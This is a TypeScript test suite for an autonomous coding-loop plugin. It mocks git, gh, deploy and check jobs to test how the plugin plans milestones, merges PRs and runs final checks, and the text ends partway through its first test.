import { describe, expect, mock, test } from 'claude-code/testing'
import type { TestBody } from 'claude-code/testing'
import type { HookStream, TurnStepChunk, TurnStepInput, TurnStepResult } from 'claude-code'

import { deployMerged } from './deploy-run'
import { cells } from './graph'
import { endedForNobody, shellOwners } from './leftover'
import { parseQueue } from './plan'
import { mergeLog, mergeQueue } from './unwritten'
import { damageTo, wholeLog } from './copies'

type On = Parameters<TestBody>[1]
type Engine = Parameters<TestBody>[0]

// A plan that deploys nothing, for runs that are not about deploying.
const PLAN = '## Goal\nadd and sub work\n\nFinal check: `python3 -m unittest -q`\nDeploy: none (a library; nothing runs anywhere)\n\n## Milestones\n1. add\n2. sub\n\n## Decisions\n'
const PLAN_DEPLOY = PLAN.replace('Deploy: none (a library; nothing runs anywhere)', 'Deploy: `bash scripts/deploy.sh`\nSmoke check: `curl -fsS http://localhost:8080/health`\nScan: none (a test fixture)')
const QUEUE = '- [ ] add() returns a+b :: check: python3 -m unittest -q test_add\n- [ ] sub() returns a-b :: check: python3 -m unittest -q test_sub\n'
// The worktrees and branches the loop makes for QUEUE's lines.
const WT1 = '/repo/worktrees/goal-01-add-returns-a-b'
const BR1 = 'goal/01-add-returns-a-b'
const WT2 = '/repo/worktrees/goal-02-sub-returns-a-b'
const BR2 = 'goal/02-sub-returns-a-b'
const LOG = '/repo/.claude/goal-loop.log'
const GOALS = '/repo/.claude/goals.md'
const STOP = { stop_hook_active: false, last_assistant_message: 'done', transcript_path: '/tmp/s.jsonl' }
const USAGE = { input_tokens: 1, output_tokens: 1, cache_creation_input_tokens: 0, cache_read_input_tokens: 0 }
const MIN = 60_000
const TICK = 30_000
// The run's piece of the status line in this world's home.
const PIECE = '/home/.claude/statusline/me/auto-claude.txt'

// The machine beneath the plugin: files in memory, git, gh and checks answered
// by argv, the evaluator by a queue of verdicts.
function world(on: On, store: Record<string, unknown> = {}) {
  const w = {
    files: new Map<string, string>([['/repo/.git/info/exclude', ''], ['/tmp/s.jsonl', '']]),
    prompts: [] as string[],
    // What each prompt carried beside its text.
    promptContexts: [] as (readonly string[] | undefined)[],
    commands: [] as string[],
    // Prompts and commands in the order they reached the engine.
    order: [] as string[],
    // /effort is refused (a host's limit, an engine without it).
    effortFails: false,
    // This Claude Code process, as auto-claude names it in its environment (a new one after a restart).
    proc: 'p1',
    // Environment variables the session sees besides HOME and AUTO_CLAUDE_PROCESS (AUTO_CLAUDE_DRILL...).
    env: {} as Record<string, string>,
    // The merged settings the session reads ($.settings.read).
    settings: {} as Record<string, unknown>,
    // This plugin's own manifest as the session reads it at load, and the paths it was read at.
    manifest: undefined as string | undefined,
    manifestReads: [] as string[],
    // What /reload-plugins answers (an interactive session's reply; a headless one refuses).
    reloadReply: 'Reloaded: 4 plugins · 0 skills · 0 agents · 6 hooks · 0 plugin MCP servers · 0 plugin LSP servers',
    // Commands the engine has (/goal where it exists).
    commandNames: [] as string[],
    runs: [] as string[],
    notifies: [] as string[],
    pushes: [] as string[],
    // Every `git worktree add` (not --detach): the loop's milestone worktrees and remade ones.
    adds: [] as string[],
    checkExit: 0,
    // The final check runs as a job (1.72.0): how many were started, and what its exit
    // file holds. undefined: w.checkExit; null: the job never ends (a cut or a hang).
    finalJobStarts: 0,
    finalJobExit: undefined as number | null | undefined,
    finalJobOut: 'final check output\n',
    // The job's process group is gone (killed from outside) while its exit file
    // was never written (1.72.0).
    finalJobDead: false,
    // Nothing can be written beside the run's files (1.96.0).
    diskFull: false,
    onAdd: undefined as (() => void) | undefined,
    // When a file was last written, where that matters (1.97.0); else it was long ago.
    mtimes: {} as Record<string, number>,
    // git as it is over a worktree with uncommitted changes: it refuses to remove one.
    keepsFolders: false,
    dirty: '',
    verdicts: [] as string[],
    evaluations: 0,
    // The output budget each model.complete call asked for, and how many judge calls
    // come back unanswered (empty-reply) before the queue answers (1.73.0).
    completes: [] as number[],
    emptyReply: 0,
    // The session's directory (its primary working directory).
    cwd: '/repo',
    // What `gh pr checks` reports (all checks), and with --required (undefined: none are required).
    checks: '[{"bucket":"pass"}]',
    required: undefined as string | undefined,
    ciLooks: 0,
    merged: [] as string[],
    // `gh pr merge` answers an error (a lost reply), and what `gh pr view` says of the PR.
    mergeFails: false,
    emptyBranch: false,
    sessionId: 'me',
    // `gh pr merge` refused outright (a conflict, a required review): the PR stays open.
    mergeRefused: false,
    // What GitHub says when it refuses the merge, and the PR head's statusCheckRollup (1.61.0).
    refusal: 'GraphQL: Pull request is not mergeable: review required',
    rollup: [] as Array<Record<string, string>>,
    // gh pr view cannot show the checks (GitHub's rate limit).
    rollupFails: false,
    // `gh api repos/o/r/rules/branches/main` (the default branch's rulesets); protection answers 404.
    rules: '[]',
    prState: 'OPEN',
    // `gh run list` for a PR's branch.
    runList: '[]',
    // Worktree directories removed from under the run, and whether their branches went too.
    gone: new Set<string>(),
    branchGone: false,
    // The check's exit in a fresh checkout, when it differs from the builder's worktree.
    freshExit: undefined as number | undefined,
    // GitHub CI mode, a branch push whose git cannot be spawned, an SSH push refused.
    github: false,
    gitGone: false,
    sshDenied: false,
    repo: true,
    // The PR branch's head on the remote, when it should read other than its default.
    prHead: undefined as string | undefined,
    // The head GitHub shows for the PR (`gh pr view --json headRefOid`); undefined: it does not say.
    oid: undefined as string | undefined,
    conflict: false,
    runListFails: false,
    // What `gh pr view --json headRefName,...` says of a PR the run did not build (1.25.0).
    extState: 'OPEN',
    // Run once, in the middle of a tick, when a command starting with `match` runs.
    midRun: undefined as { match: string; go: ($: Engine) => void; fired?: boolean } | undefined,
    // How many times each path was written.
    writes: new Map<string, number>(),
    // Directories made by `mkdir <dir>` (not -p) and removed by `rm -rf`, as atomically as a
    // file system makes them; undefined: every mkdir succeeds. Opt-in, as `gh pr create` names
    // every PR #7 here and the landed claim would read a second #7 as landed already.
    dirs: undefined as Set<string> | undefined,
    // The session stands in a worktree of its own, not in the main checkout (1.95.0).
    ownWorktree: false,
    // What another session does while this one asks git where it stands.
    whileLooking: undefined as (() => void) | undefined,
    // The processes of the host by pid, each with what it began at (1.90.0); `self` is the session's.
    processes: {} as Record<string, string>,
    // How long a `bash -lc <command>` takes on the clock, and how many of them ran at once at most.
    cmdTakes: new Map<string, number>(),
    cmdsNow: 0,
    later: [] as Array<{ at: number; go: () => void }>,
    cmdsAtOnce: 0,
    // How the next check jobs end (1.89.0): an exit, 'hangs' (its files appear when a test writes
    // them), or 'dies' without an exit. None left: as the check does.
    checkJob: [] as Array<number | 'hangs' | 'dies'>,
    checkJobAlive: false,
    checkJobs: 0,
    // The deploy job (1.87.0) does not end: its files appear when a test calls deployEnds().
    deployHeld: false,
    deployEnds: () => {},
    // The deploy job's process group is gone without an exit.
    deployDead: false,
    deployJobs: 0,
    // Run when the run's record is read for the `at`th time from now.
    onGet: undefined as { at: number; go: () => void | Promise<void> } | undefined,
    // A process whose argv starts with this never returns: the tick that ran it hangs.
    hang: undefined as string | undefined,
    origin: true,
    originHead: 'origin/main',
    remoteHead: 'main',
    // `git for-each-ref refs/heads/goal/`.
    branches: '',
    // `git log --format=%h %s origin/<headRef>..<headRef>`: commits a goal branch holds past its PR's head.
    pastPr: '',
    unwritable: new Set<string>(),
    // The deploy command's and the smoke check's exits, and the deploy scripts not on main yet.
    deployExit: 0,
    smokeExit: 0,
    missing: new Set<string>(),
    // Every `git rebase`, and whether a stacked branch's rebase --onto conflicts.
    rebases: [] as string[],
    rebaseFails: false,
    // What git prints for a command that holds these words, and its exit.
    gitSays: [] as [string, string, number?][],
    // Exits of particular `bash -lc <command>` runs (a wait's after and alive), over checkExit.
    cmdExit: new Map<string, number>(),
    // What those runs print (a wait's progress).
    cmdOut: new Map<string, string>(),
    // Slack webhook posts through $.http.fetch (the text of each), and whether Slack refuses them.
    slack: [] as string[],
    slackDown: false,
    // Each Slack post's whole JSON body (text and blocks).
    slackBodies: [] as Array<{ text?: string; blocks?: any[] }>,
    // The deploy scan `scan-tool`: its exit and output on the merged head, and on the commit the run started from.
    scanHead: { code: 0, out: '' },
    scanBase: { code: 0, out: '' },
    // Standby: `gh issue list` for the label, the default branch tip, context fill and compactions.
    issueList: '[]',
    tip: 'tip',
    contextPercent: 50,
    compacts: 0,
    // The diff gate: `git merge-base` (empty: none, so the gate is skipped), `git diff --name-status` and the patch.
    mergeBase: '',
    // .claude/protected.json as `git show <default>:.claude/protected.json` prints it (empty: none).
    protectedJson: '',
    nameStatus: '',
    patch: '',
    // The comment pass (1.26.0): what `git rev-parse HEAD` prints in a new worktree (empty: nothing, so no pass) and the branch's own diff.
    headSha: '',
    branchPatch: '',
    // 1.68.0: `git merge-base HEAD <default ref>` in the worktree (empty: none), the `A B` pairs
    // `merge-base --is-ancestor` answers 0 for, and a patch per `git diff` range (else branchPatch).
    branchBase: '',
    ancestors: [] as string[],
    branchPatches: {} as Record<string, string>,
    // `find` in a drill folder (the drill's comment pass).
    findOut: '',
    // The linear-agent Worker behind curl: events served once each, every call, and whether it is down.
    agent: { events: [] as unknown[], calls: [] as Array<{ method: string; path: string; body: any }>, down: false, failPosts: false, nextIssue: 101, fingerprints: [] as string[], issueFails: 0, triaged: true, closed: [] as string[], issueReadFails: false, slack: false, decisions: {} as Record<string, { choice: string; user: string; at: number }> },
    store: new Map<string, unknown>(),
    clock: mock.clock(on, { now: 1_000 }),
  }
  const removed = (path: string) => [...w.gone].some(g => path === g || path.startsWith(`${g}/`))
  const exists = (path: string) => w.files.has(path) || (!path.includes('/.claude/') && !removed(path))
  // The plugin store, as the engine keeps it (JSON in, JSON out), where a test can read and set it.
  const clone = (v: unknown) => (v === undefined ? undefined : JSON.parse(JSON.stringify(v)))
  for (const [k, v] of Object.entries(store)) w.store.set(k, clone(v))
  on('store.get', (_, e) => {
    const value = clone(w.store.get(e.key))
    if (e.key === 'auto:/repo' && w.onGet !== undefined && --w.onGet.at === 0) {
      const until = w.onGet.go()
      if (until !== undefined) return until.then(() => ({ value }))
    }
    return { value }
  })
  on('store.set', (_, e) => {
    w.store.set(e.key, clone(e.value))
    return { value: undefined }
  })
  on('store.delete', (_, e) => {
    w.store.delete(e.key)
    return { value: undefined }
  })
  on('store.keys', () => ({ value: [...w.store.keys()] }))
  on('tool.register', (_, e) => ({ value: { tool: `mcp__auto-claude__${e.name}` } }))
  on('command.register', (_, e) => ({ value: { command: e.name } }))
  on('command.list', () => ({ value: w.commandNames.map(name => ({ name })) as never }))
  on('session.start', (_, e) => ({ cwd: e.cwd }))
  on('session.id', () => ({ value: w.sessionId }))
  on('session.cwd', () => ({ value: w.cwd }))
  on('prompt.compose', () => ({ sections: [] }))
  on('classic.Stop', () => ({}))
  on('classic.StopFailure', () => ({}))
  on('classic.CwdChanged', () => ({}))
  on('turn.start', (_, e) => ({ turnId: e.turnId }) as never)
  on('turn.complete', (_, e) => ({ text: e.answer }) as never)
  on('tool.call', () => ({ result: 'ran' }))
  on('ui.toast', () => ({ value: undefined }))
  on('ui.log', () => ({ value: undefined }))
  on('ui.notify', (_, e) => {
    w.notifies.push(e.text)
    return { value: { isSent: true as const, channel: 'terminal_bell' as const } }
  })
  on('http.fetch', (_, e) => {
    if (w.slackDown) return { value: { status: 500, ok: false, headers: {}, text: `boom at ${e.url}` } }
    const body = JSON.parse(e.init?.body ?? '{}') as { text?: string; blocks?: any[] }
    w.slack.push(String(body.text))
    w.slackBodies.push(body)
    return { value: { status: 200, ok: true, headers: {}, text: 'ok' } }
  })
  on('session.usage', () => ({ value: { context: { window: 200_000, percent: w.contextPercent } } as never }))
  on('session.compact', () => {
    w.compacts++
    return { skip: 'test' } as never
  })
  on('env.get', (_, e) => ({ value: e.name in w.env ? w.env[e.name] : e.name === 'AUTO_CLAUDE_PROCESS' ? w.proc : e.name.startsWith('AUTO_CLAUDE_') ? undefined : '/home' }) as never)
  on('fs.read', (_, e) => {
    if (e.path.endsWith('/.claude-plugin/plugin.json') && w.manifest !== undefined) {
      w.manifestReads.push(e.path)
      return { value: w.manifest }
    }
    const t = w.files.get(e.path)
    return t === undefined ? { deny: `ENOENT ${e.path}` } : { value: t }
  })
  on('fs.stat', (_, e) => (w.files.has(e.path) ? ({ value: { kind: 'file', size: 1, mtimeMs: w.mtimes[e.path] ?? -1e9, isLink: false, realPath: e.path } } as never) : { deny: `ENOENT ${e.path}` }))
  on('fs.exists', (_, e) => ({ value: exists(e.path) }))
  on('fs.write', (_, e) => {
    if (w.diskFull && e.path.startsWith('/repo/.claude/')) return { deny: `ENOSPC: no space left on device, write ${e.path}` }
    if (w.unwritable.has(e.path)) return { deny: `EACCES ${e.path}` }
    w.files.set(e.path, e.text)
    w.writes.set(e.path, (w.writes.get(e.path) ?? 0) + 1)
    return { value: undefined }
  })
  on('settings.read', (_, e) => {
    const key = (e as { key?: string }).key
    return { value: key === undefined ? w.settings : w.settings[key] } as never
  })
  on('prompt.submit', (_, e) => {
    w.prompts.push(e.text)
    w.promptContexts.push(e.context)
    w.order.push(`prompt ${e.text.slice(0, 40)}`)
    return { text: e.text }
  })
  on('command.run', (_, e) => {
    if (e.command === 'effort' && w.effortFails) throw new Error('refused past a host limit')
    w.commands.push(`${e.command} ${e.args ?? ''}`.trim())
    w.order.push(`/${e.command} ${e.args ?? ''}`.trim())
    if (e.command === 'reload-plugins') return { text: w.reloadReply }
    return { text: 'ok' }
  })
  on('model.complete', (_, e) => {
    const budget = (e as { maxTokens?: number }).maxTokens ?? 0
    w.completes.push(budget)
    if (w.emptyReply > 0 && budget === 4000) {
      w.emptyReply--
      return { value: { isAnswered: false as const, reason: 'empty-reply' } }
    }
    w.evaluations++
    const text = w.verdicts.shift() ?? '{"clauses": [{"clause": "the goal", "evidence": "x", "met": false}], "met": false, "reason": "x"}'
    if (text === 'throw') throw new Error('blocked model')
    return { value: { isAnswered: true as const, text, usage: USAGE } }
  })
  on('process.run', (_, e) => {
    const a = e.argv.join(' ')
    if (w.midRun !== undefined && w.midRun.fired !== true && a.startsWith(w.midRun.match)) {
      w.midRun.fired = true
      w.midRun.go(_ as unknown as Engine)
    }
    w.runs.push(a)
    if (w.hang !== undefined && a.startsWith(w.hang)) return new Promise<never>(() => {})
    const ok = (stdout = '', exitCode = 0, stderr = '') => ({ value: { exitCode, stdout, stderr, isStdoutTruncated: false, isStderrTruncated: false } })
    const cwd = String(e.init?.cwd ?? '')
    // git cannot start in a directory that is gone (Bun: posix_spawn ENOENT).
    if (cwd !== '' && removed(cwd)) return ok('', -1)
    if (a.includes('--git-dir --git-common-dir')) {
      w.whileLooking?.()
      w.whileLooking = undefined
      return ok(`${w.ownWorktree ? '/repo/.git/worktrees/paper' : '/repo/.git'}\n/repo/.git\n`)
    }
    if (a.includes('--git-common-dir')) return w.repo ? ok('/repo/.git\n') : ok('', 128)
    if (w.dirs !== undefined && e.argv[0] === 'mkdir' && e.argv[1] !== '-p') {
      const dir = String(e.argv[1])
      if (w.dirs.has(dir)) return ok('', 1, `mkdir: ${dir}: File exists`)
      w.dirs.add(dir)
      return ok()
    }
    if (w.dirs !== undefined && e.argv[0] === 'rm') w.dirs.delete(String(e.argv.at(-1)))
    if (e.argv[0] === 'curl') {
      const url = String(e.argv.at(-1))
      const at = e.argv.indexOf('--data-binary')
      w.agent.calls.push({ method: String(e.argv[e.argv.indexOf('-X') + 1]), path: url.replace('https://agent.test', ''), body: at > 0 ? JSON.parse(String(e.argv[at + 1])) : undefined })
      if (w.agent.down) return ok('', 7, 'curl: (7) Failed to connect to agent.test port 443')
      if (url.includes('/v1/events')) return ok(`${JSON.stringify({ events: w.agent.events.splice(0) })}\n200`)
      if (url.includes('/v1/fingerprints')) return ok(`${JSON.stringify({ fingerprints: w.agent.fingerprints })}\n200`)
      if (url.endsWith('/health')) return ok(`${JSON.stringify({ ok: true, installed: true, slack: w.agent.slack })}\n200`)
      if (url.includes('/v1/decisions?tokens=')) {
        const asked = url.split('tokens=')[1]!.split(',')
        return ok(`${JSON.stringify({ decisions: Object.fromEntries(Object.entries(w.agent.decisions).filter(([t]) => asked.includes(t))) })}\n200`)
      }
      if (w.agent.failPosts) return ok('{"error":"the app is not installed yet"}\n409')
      if (url.endsWith('/v1/issue') && w.agent.issueFails > 0) {
        w.agent.issueFails--
        return ok('{"error":"Linear API 502"}\n502')
      }
      if (url.endsWith('/v1/issue')) {
        // Like Linear: a created issue's fingerprint marker is found by the next lookup.
        const body = w.agent.calls.at(-1)!.body as { description?: string }
        for (const m of String(body.description ?? '').matchAll(/auto-claude:fp=[a-z-]+:[0-9a-f]{12}/g)) w.agent.fingerprints.push(m[0])
        const n = w.agent.nextIssue++
        return ok(`${JSON.stringify({ ok: true, id: `iss-${n}`, identifier: `AGT-${n}`, url: `https://linear.app/x/issue/AGT-${n}`, triaged: w.agent.triaged })}\n200`)
      }
      return ok('{"ok":true}\n200')
    }
    if (a.includes(' init')) {
      w.repo = true
      return ok()
    }
    if (a.includes('for-each-ref')) return ok(w.branches)
    if (a.includes(' log --format=%h %s origin/')) return ok(w.pastPr)
    if (a.includes(':.claude/protected.json')) return w.protectedJson === '' ? ok('', 128, 'fatal: path does not exist') : ok(w.protectedJson)
    if (a.includes(' merge-base --is-ancestor ')) return ok('', w.ancestors.includes(e.argv.slice(-2).join(' ')) ? 0 : 1)
    if (a.includes(' merge-base HEAD ')) return ok(w.branchBase ? `${w.branchBase}\n` : '', w.branchBase ? 0 : 1)
    if (a.includes(' merge-base ')) return ok(w.mergeBase ? `${w.mergeBase}\n` : '', w.mergeBase ? 0 : 1)
    if (a.includes(' diff --name-status ')) return ok(w.nameStatus)
    if (a.includes(' diff -M ')) return ok(w.patch)
    if (a.includes('symbolic-ref --short HEAD')) return ok('main\n')
    if (e.argv[0] === 'mv') {
      const [from, to] = e.argv.slice(-2) as [string, string]
      const text = w.files.get(from)
      if (text === undefined) return ok('', 1)
      w.files.set(to, text)
      w.files.delete(from)
      return ok()
    }
    if (a.endsWith(' remote')) return ok(w.origin ? 'origin\n' : '')
    if (a.includes(' remote get-url ')) return ok('git@github.com:o/r.git\n')
    if (a.includes('symbolic-ref')) return w.originHead === '' ? ok('', 128) : ok(`${w.originHead}\n`)
    if (a.includes('ls-remote --symref')) return ok(`ref: refs/heads/${w.remoteHead}\tHEAD\nabc123\tHEAD\n`)
    if (a.startsWith('gh repo view')) return ok('', w.github ? 0 : 1)
    if (a.includes(' rev-list --count ') && w.emptyBranch) return ok('0\n')
    if (a.startsWith('gh pr create')) return ok('https://github.com/o/r/pull/7\n')
    if (a.startsWith('gh pr checks')) {
      if (a.includes('--required')) {
        if (w.required === undefined) return ok('', 1, "no required checks reported on the 'x' branch")
        w.ciLooks++
        return ok(w.required)
      }
      w.ciLooks++
      return ok(w.checks)
    }
    if (a.startsWith('gh pr view') && a.includes('headRefName')) return ok(JSON.stringify({ state: w.extState, headRefName: 'feat/x', headRefOid: 'abc', isCrossRepository: false, title: 'Feat X' }))
    if (a.startsWith('gh pr view') && a.includes('statusCheckRollup') && w.rollupFails) return ok('', 1, 'GraphQL: API rate limit exceeded')
    if (a.startsWith('gh pr view')) return ok(JSON.stringify({ state: w.prState, mergeable: w.conflict ? 'CONFLICTING' : 'MERGEABLE', ...(a.includes('headRefOid') && w.oid !== undefined ? { headRefOid: w.oid } : {}), ...(a.includes('statusCheckRollup') ? { mergeStateStatus: w.mergeRefused ? 'BLOCKED' : 'CLEAN', statusCheckRollup: w.rollup } : {}) }))
    if (a.startsWith('gh api repos/o/r/rules/branches/')) return ok(w.rules)
    if (a.startsWith('gh api repos/o/r/branches/') && a.endsWith('/protection/required_status_checks')) return ok('{"message":"Not Found"}', 1)
    if (a.startsWith('gh pr merge')) {
      if (w.mergeRefused) return ok('', 1, w.refusal)
      w.merged.push(a)
      if (w.mergeFails) {
        w.prState = 'MERGED'
        return ok('', 1, 'HTTP 502: Bad Gateway')
      }
      return ok()
    }
    if (a.startsWith('gh pr reopen')) {
      w.prState = 'OPEN'
      return ok()
    }
    if (a.startsWith('gh run list')) return w.runListFails ? ok('', 1, 'HTTP 502') : ok(w.runList)
    if (a.startsWith('gh issue list')) return ok(w.issueList)
    if (e.argv[0] === 'find') return ok(w.findOut)
    if (/^(?:mv -f|rm -f) \/repo\/\.git\/auto-claude\/copies\//.test(a)) {
      const [, , from, to] = e.argv.map(String)
      if (to !== undefined) w.files.set(to, w.files.get(from!)!)
      w.files.delete(from!)
      return ok('')
    }
    const says = e.argv[0] === 'git' ? w.gitSays.find(([words]) => a.includes(words)) : undefined
    if (says !== undefined) return ok(says[1], says[2] ?? 0)
    // What carry() asks of git (1.86.0): the merge gives the files the rebase gives, or a conflict.
    if (/ rev-parse --verify \S+\^\{commit\}$/.test(a)) return ok('a'.repeat(40))
    if (a.includes(' commit-tree ')) return ok('c'.repeat(40))
    if (a.includes(' merge-tree ') || a.endsWith(' rev-parse --verify HEAD^{tree}')) return w.rebaseFails ? ok(`${'e'.repeat(40)}\ncalc.py`, 1) : ok('e'.repeat(40))
    if (a.endsWith(' rev-parse HEAD') && w.headSha !== '') return ok(`${w.headSha}\n`)
    if (a.includes(' diff --no-ext-diff --unified=0 ')) return ok(w.branchPatches[e.argv[e.argv.length - 1]!] ?? w.branchPatch)
    if (/ rev-parse (origin\/)?main$/.test(a)) return ok(`${w.tip}\n`)
    if (e.argv[0] === 'test' && e.argv[1] === '-d') return ok('', w.gone.has(String(e.argv[2])) ? 1 : 0)
    if (e.argv[0] === 'test' && e.argv[1] === '-e') return ok('', w.missing.has(String(e.argv[2])) ? 1 : 0)
    if (w.prHead !== undefined && a.includes('rev-parse --verify --quiet origin/goal/')) return ok(`${w.prHead}\n`)
    if (a.includes('rev-parse --verify')) return w.branchGone ? ok('', 1) : ok(`tip-of-${String(e.argv.at(-1)).replace(/\^\{commit\}$/, '')}\n`)
    if (a.includes(' rebase ')) w.rebases.push(a)
    if (a.includes(' rebase --onto') && w.rebaseFails) return ok('', 1, 'CONFLICT (content): Merge conflict in calc.py')
    if (w.keepsFolders && /worktree remove \/repo\/worktrees\/goal-/.test(a)) return ok("fatal: contains modified or untracked files, use --force to delete it", 128)
    if (a.includes('worktree add') && !a.includes('--detach')) {
      w.onAdd?.()
      w.adds.push(a)
      w.gone.delete(String(e.argv[5]))
    }
    // The detached final check (1.72.0): one short call starts it, then its exit file
    // is read by later ticks. The job's check is not run here; its result is what
    // this world says the merged check does.
    if (e.argv[0] === 'bash' && a.includes('nohup bash') && a.includes('/worktrees/auto-final.job/job.sh')) {
      w.finalJobStarts++
      // The real start moves the old exit aside and truncates out.
      w.files.delete('/repo/worktrees/auto-final.job/exit')
      w.files.delete('/repo/worktrees/auto-final.job/out')
      if (w.finalJobExit !== null) {
        const code = w.finalJobExit ?? w.checkExit
        w.files.set('/repo/worktrees/auto-final.job/out', w.finalJobOut)
        w.files.set('/repo/worktrees/auto-final.job/exit', `${code}\n`)
      }
      return ok('4242\n')
    }
    // The check job (1.89.0): w.checkJob is how it ends.
    if (e.argv[0] === 'bash' && a.endsWith('/worktrees/auto-verify.job')) {
      const job = '/repo/worktrees/auto-verify.job'
      if (a.includes('nohup bash')) {
        const command = w.files.get(`${job}/check.sh`)?.trimEnd() ?? ''
        w.runs.push(`bash -lc ${command}`)
        w.checkJobs++
        w.files.set(`${job}/check.began`, String(Math.floor(w.clock.now() / 1000)))
        const end = w.checkJob.shift()
        w.checkJobAlive = end === 'hangs'
        if (end === undefined) w.files.set(`${job}/check.exit`, String(w.cmdExit.get(command) ?? w.freshExit ?? w.checkExit))
        else if (typeof end === 'number') w.files.set(`${job}/check.exit`, String(end))
        return ok('6161\n')
      }
      if (a.startsWith('bash -c rm -rf -- ')) {
        w.checkJobAlive = false
        for (const f of [...w.files.keys()]) if (f.startsWith(`${job}/`)) w.files.delete(f)
      }
      if (a.includes('kill -TERM')) w.checkJobAlive = false
      return ok('', w.checkJobAlive || a.startsWith('bash -c rm -rf -- ') ? 0 : 1)
    }
    // The deploy job (1.87.0): its steps run here, as far as the run log and the exits go.
    if (e.argv[0] === 'bash' && a.includes('nohup bash') && a.endsWith('/worktrees/auto-deploy.job')) {
      const job = '/repo/worktrees/auto-deploy.job'
      const step = (name: string, code: number) => {
        const command = w.files.get(`${job}/${name}.sh`)
        if (command === undefined) return 0
        w.runs.push(`bash -lc ${command.trimEnd()}`)
        w.files.set(`${job}/${name}.exit`, `${code}\n`)
        return code
      }
      w.deployJobs++
      w.deployEnds = () => void (step('deploy', w.deployExit) === 0 && step('smoke', w.smokeExit))
      if (!w.deployHeld && !w.deployDead) w.deployEnds()
      return ok('5151\n')
    }
    if (e.argv[0] === 'bash' && a.startsWith('bash -c rm -rf -- ') && a.endsWith('/auto-deploy.job')) {
      for (const f of [...w.files.keys()]) if (f.startsWith('/repo/worktrees/auto-deploy.job/')) w.files.delete(f)
      return ok()
    }
    if (e.argv[0] === 'bash' && String(e.argv[2]).startsWith('pid=$(cat') && a.endsWith('/auto-deploy.job')) return ok('', w.deployHeld && !w.deployDead ? 0 : 1)
    if (e.argv[0] === 'bash' && String(e.argv[2]).startsWith('kill -0')) {
      // A job with no exit file and no result yet is still running; one that
      // already wrote its exit has ended.
      return ok('', w.finalJobExit === null && !w.finalJobDead ? 0 : 1)
    }
    if (e.argv[0] === 'bash' && String(e.argv[2]).startsWith('ps -p')) {
      return ok(`bash /repo/worktrees/auto-final.job/job.sh\n`, w.finalJobExit === null && !w.finalJobDead ? 0 : 1)
    }
    if (e.argv[0] === 'bash' && String(e.argv[2]).startsWith('scan-tool')) {
      const s = cwd.endsWith('/worktrees/auto-scan-base') ? w.scanBase : w.scanHead
      return ok(s.out, s.code)
    }
    if (e.argv[0] === 'bash' && String(e.argv[2]).startsWith('id=$1;')) {
      const pid = String(e.argv[4]) === '' ? 'self' : String(e.argv[4])
      return ok(w.processes[pid] ?? '', w.processes[pid] === undefined ? 1 : 0)
    }
    const takes = e.argv[0] === 'bash' ? w.cmdTakes.get(String(e.argv[2])) : undefined
    if (takes !== undefined) {
      w.cmdsAtOnce = Math.max(w.cmdsAtOnce, ++w.cmdsNow)
      return new Promise(resolve => {
        w.later.push({ at: w.clock.now() + takes, go: () => {
          w.cmdsNow--
          resolve(ok('', w.cmdExit.get(String(e.argv[2])) ?? 0))
        } })
      })
    }
    if (e.argv[0] === 'bash' && w.cmdExit.has(String(e.argv[2]))) return ok(w.cmdOut.get(String(e.argv[2])) ?? '', w.cmdExit.get(String(e.argv[2]))!)
    if (e.argv[0] === 'bash') return ok('', cwd.endsWith('/worktrees/auto-verify') && w.freshExit !== undefined ? w.freshExit : w.checkExit)
    if (a.includes('status --porcelain') && !a.includes('--untracked-files')) return ok(w.dirty)
    if (w.gitGone && a.includes(' push -u ')) return ok('', -1, "posix_spawn 'git' ENOENT")
    if (w.sshDenied && a.includes(' push -u origin ')) return ok('', 128, 'git@github.com: Permission denied (publickey).\nfatal: Could not read from remote repository.')
    if (a.includes(' push ')) {
      w.pushes.push(a)
      return ok()
    }
    return ok()
  })
  return w
}

type W = ReturnType<typeof world>

const cmd = ($: Engine, args: string) => $.command.run({ command: 'auto-claude', args, origin: { kind: 'composer' }, presentation: { isFullscreen: false, columns: 80 } })
const ready = ($: Engine) => $.tool.call({ tool: 'mcp__auto-claude__auto_plan_ready' } as never)
const compose = ($: Engine) => $.prompt.compose({ sections: [], text: '', model: 'claude-opus-5-5', promptModel: 'claude-opus-5-5', surfaces: [], tools: [], outputStyle: null, traits: [] } as never)
const turnStart = ($: Engine) => $.turn.start({ text: '', turnId: 't' } as never)
// One poll of a session that takes every prompt sent to it and does nothing with it.
async function idleTick($: Engine, w: W) {
  const before = w.prompts.length
  await w.clock.advance(TICK)
  if (w.prompts.length === before) return
  await turnStart($)
  await turnEnd($)
}
const turnEnd = ($: Engine) => $.turn.complete({ answer: 'waiting', reason: 'answer', turnId: 't', durationMs: 1, isAborted: false } as never)

// Starts a run, plans it and lets the first milestone start (its worktree and kickoff).
async function planned($: Engine, w: W, plan = PLAN, start = 'start --once') {
  await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
  await cmd($, start)
  w.files.set('/repo/.claude/auto-plan.md', plan)
  w.files.set(GOALS, QUEUE)
  await ready($)
  await w.clock.advance(1_200)
}

// The model finishes the milestone it is building: the check passes, the judge
// says met. `then` sets up what shipping meets, before the driver looks.
async function meet($: Engine, w: W, then?: () => void) {
  w.verdicts.push('{"clauses": [{"clause": "the goal", "evidence": "tests pass", "met": true}], "met": true, "reason": "tests pass"}')
  const stop = await $.classic.Stop(STOP)
  then?.()
  await w.clock.advance(1_200)
  return stop
}

const deployRuns = (w: W) => w.runs.filter(r => r.startsWith('bash -lc ') && (r.includes('deploy.sh') || r.includes('curl')))

describe('a run, local CI', () => {
  test('plan → the loop builds each milestone → merged into main one at a time → final check → done', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    expect((await cmd($, 'start --once add and sub')).text).toContain('local CI, merges into main, deploys as the plan says')
    await w.clock.advance(200)
    expect(w.prompts[0]).toContain('Their aim: add and sub')
    // No files to steer a loop in another plugin any more.
    expect(w.files.has('/repo/.claude/goal-loop.base')).toBe(false)
    expect(w.files.has('/repo/.claude/goal-loop.gate')).toBe(false)
    expect(w.files.get('/repo/.claude/goal-loop.deny')).toContain('gh\\s+pr\\s+merge')
    expect(w.files.get('/repo/.git/info/exclude')).toContain('.claude/goals.md')

    expect(String((await ready($)).result)).toContain('Not ready')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, QUEUE)
    const accepted = String((await ready($)).result)
    expect(accepted).toContain('Plan accepted: 2 milestone(s)')
    expect(accepted).toContain('deploys nothing (a library; nothing runs anywhere)')
